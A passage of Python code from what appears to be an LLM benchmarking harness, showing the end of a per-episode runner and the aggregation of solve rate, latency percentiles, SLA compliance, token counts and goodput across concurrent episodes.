                msgs.append({"role": "user", "content": f"Validation error: {reason}. Retry and output strictly valid JSON."})
        e2e_ok = ok and bool(e2es) and e2es[-1] <= e2e_sla_s
        ttft_ok = ok and bool(ttfts) and max(ttfts) <= ttft_sla_s
        return {
            "ok": ok,
            "e2e_ok": e2e_ok,
            "ttft_ok": ttft_ok if stream else None,
            "calls": calls,
            "p_toks": p_toks,
            "c_toks": c_toks,
            "e2es": e2es,
            "ttfts": ttfts,
            "errors": errs,
        }

    t_start = time.perf_counter()
    if concurrency <= 1:
        rows = [_run_one(ep) for ep in episodes]
    else:
        with ThreadPoolExecutor(max_workers=concurrency) as pool:
            rows = list(pool.map(_run_one, episodes))
    wall_s = max(time.perf_counter() - t_start, 1e-6)

    solved = sum(1 for r in rows if r["ok"])
    e2e_within_sla = sum(1 for r in rows if r["e2e_ok"])
    ttft_within_sla = sum(1 for r in rows if r["ttft_ok"] is True) if stream else None
    latencies = [x for r in rows for x in r["e2es"]]
    ttfts = [x for r in rows for x in r["ttfts"]]
    errors = [e for r in rows for e in r["errors"]]

    return {
        "episodes_total": len(episodes),
        "episodes_solved": solved,
        "solve_rate": round(solved / max(1, len(episodes)), 4),
        "concurrency": concurrency,
        "stream": stream,
        "e2e_within_sla_rate": round(e2e_within_sla / max(1, len(episodes)), 4),
        "ttft_within_sla_rate": round(ttft_within_sla / max(1, len(episodes)), 4) if ttft_within_sla is not None else None,
        "total_calls": sum(r["calls"] for r in rows),
        "total_prompt_tokens": sum(r["p_toks"] for r in rows),
        "total_completion_tokens": sum(r["c_toks"] for r in rows),
        "wall_s": round(wall_s, 3),
        "ttft_p50_s": percentile(ttfts, 50) if ttfts else None,
        "ttft_p95_s": percentile(ttfts, 95) if ttfts else None,
        "e2e_lat_p50_s": percentile(latencies, 50),
        "e2e_lat_p95_s": percentile(latencies, 95),
        "e2e_lat_p99_s": percentile(latencies, 99),
        "goodput_eps_per_min": round((solved / wall_s) * 60.0, 3),
        "errors": errors,
    }
